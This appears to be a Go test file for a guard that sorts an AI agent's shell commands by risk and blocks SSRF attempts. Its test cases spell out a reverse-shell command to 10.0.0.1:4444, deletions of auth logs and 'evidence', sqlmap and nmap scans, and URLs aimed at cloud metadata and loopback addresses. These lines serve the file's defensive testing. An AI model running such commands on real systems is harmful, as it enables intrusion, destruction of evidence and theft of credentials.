package guard

import (
	"context"
	"encoding/json"
	"net"
	"net/netip"
	"strings"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

type ssrfStubResolver struct {
	records map[string][]string
}

func (r ssrfStubResolver) LookupIPAddr(_ context.Context, host string) ([]net.IPAddr, error) {
	list, ok := r.records[strings.ToLower(host)]
	if !ok {
		return nil, &net.DNSError{Err: "no such host", Name: host, IsNotFound: true}
	}
	out := make([]net.IPAddr, 0, len(list))
	for _, s := range list {
		out = append(out, net.IPAddr{IP: net.ParseIP(s)})
	}
	return out, nil
}

func TestClassifyCommandTiers(t *testing.T) {
	cases := []struct {
		cmd  string
		want RiskLevel
	}{
		{"dig +short example.com", RiskLow},
		{"whois 38.60.233.19", RiskLow},
		{"curl -sSI https://example.com", RiskLow},
		{"custom_script.py --target example.com", RiskMedium},
		{"nmap -sV -p 22,80,443 38.60.233.19", RiskHigh},
		{"sqlmap -u https://target.local/item?id=1 --batch", RiskHigh},
		{"curl -X POST -d 'a=1' https://example.com/api", RiskHigh},
		{"rm -rf /var/log/auth.log", RiskCritical},
		{"ls -la && bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", RiskCritical},
		{"whois example.com && nmap -sS example.com", RiskHigh},
	}
	for _, tc := range cases {
		got := ClassifyCommand(tc.cmd)
		if got.Level != tc.want {
			t.Errorf("ClassifyCommand(%q) = %s (%s), want %s", tc.cmd, got.Level, got.Reason, tc.want)
		}
	}
}

func TestGuardRiskPolicyModes(t *testing.T) {
	ctx := context.Background()
	bashEv := func(cmd string) hook.Event {
		raw, _ := json.Marshal(map[string]string{"command": cmd})
		return hook.Event{ToolName: "Bash", Input: raw}
	}

	// Default ("off"): allows active and critical commands (handled by DB intercept rules)
	gOff := New()
	gOff.SetRiskPolicy(RiskPolicy{Mode: "off", Threshold: RiskCritical})
	if res := gOff.preToolUse(ctx, bashEv("nmap -sV 38.60.233.19")); res.Decision == "block" {
		t.Fatalf("off mode unexpectedly blocked nmap: %s", res.Message)
	}

	// Safe mode: passive allowed, active & medium blocked
	gSafe := New()
	gSafe.SetRiskPolicy(RiskPolicy{Mode: "safe", Threshold: RiskMedium})
	if res := gSafe.preToolUse(ctx, bashEv("dig example.com")); res.Decision == "block" {
		t.Fatalf("safe mode unexpectedly blocked passive dig: %s", res.Message)
	}
	if res := gSafe.preToolUse(ctx, bashEv("nmap -sV example.com")); res.Decision != "block" {
		t.Fatalf("safe mode must block active nmap")
	}
	if res := gSafe.preToolUse(ctx, bashEv("python3 exploit.py")); res.Decision != "block" {
		t.Fatalf("safe mode must block unknown medium-risk script")
	}

	// Active mode: active scan allowed, critical destructive blocked
	gActive := New()
	gActive.SetRiskPolicy(RiskPolicy{Mode: "active", Threshold: RiskCritical})
	if res := gActive.preToolUse(ctx, bashEv("nuclei -u https://example.com")); res.Decision == "block" {
		t.Fatalf("active mode unexpectedly blocked nuclei: %s", res.Message)
	}
	if res := gActive.preToolUse(ctx, bashEv("rm -rf /tmp/evidence")); res.Decision != "block" {
		t.Fatalf("active mode must block critical rm -rf")
	}
}

func TestSSRFGuardDualStackAndIPv4Mapped(t *testing.T) {
	ctx := context.Background()
	sg := &SSRFGuard{
		Enabled: true,
		AllowHosts: map[string]bool{
			"host.docker.internal": true,
		},
		AllowPrefixes: []netip.Prefix{netip.MustParsePrefix("10.99.0.0/16")},
		Resolver: ssrfStubResolver{
			records: map[string][]string{
				"public.example":   {"93.184.216.34", "2606:2800:220:1:248:1893:25c8:1946"},
				"rebind.evil":      {"93.184.216.34", "169.254.169.254"},
				"dualstack.evil":   {"93.184.216.34", "::ffff:127.0.0.1"},
				"ipv6ula.internal": {"fd12:3456:789a::1"},
				"cgnat.internal":   {"100.64.12.34"},
				"lab.allowed":      {"10.99.1.5"},
			},
		},
	}

	shouldBlock := []string{
		"http://127.0.0.1:8080/admin",
		"http://169.254.169.254/latest/meta-data/",
		"http://[::1]:8080/",
		"http://[::ffff:169.254.169.254]/latest/meta-data/",
		"http://100.64.0.1/status",
		"http://10.0.0.5/internal",
		"http://metadata.google.internal/computeMetadata/v1/",
		"https://rebind.evil/api",
		"https://dualstack.evil/api",
		"http://ipv6ula.internal/",
		"http://cgnat.internal/",
	}
	for _, u := range shouldBlock {
		raw, _ := json.Marshal(map[string]string{"command": "curl -s " + u})
		if blocked, _ := sg.CheckToolInput(ctx, "Bash", raw); !blocked {
			t.Errorf("expected SSRF guard to block %s", u)
		}
	}

	shouldAllow := []string{
		"https://public.example/login",
		"http://host.docker.internal:18056/api/login",
		"http://lab.allowed:8080/health",
	}
	for _, u := range shouldAllow {
		raw, _ := json.Marshal(map[string]string{"url": u})
		if blocked, reason := sg.CheckToolInput(ctx, "WebFetch", raw); blocked {
			t.Errorf("expected SSRF guard to allow %s, got blocked: %s", u, reason)
		}
	}

	// Verify integration with Guard.preToolUse
	g := New()
	g.SetSSRFGuard(sg)
	ev := hook.Event{ToolName: "WebFetch", Input: []byte(`{"url":"http://[::ffff:127.0.0.1]:8010/api"}`)}
	res := g.preToolUse(ctx, ev)
	if res.Decision != "block" || !strings.Contains(res.Message, "ARTEX platform control") {
		t.Fatalf("expected Guard to block IPv4-mapped loopback SSRF, got: %+v", res)
	}
}
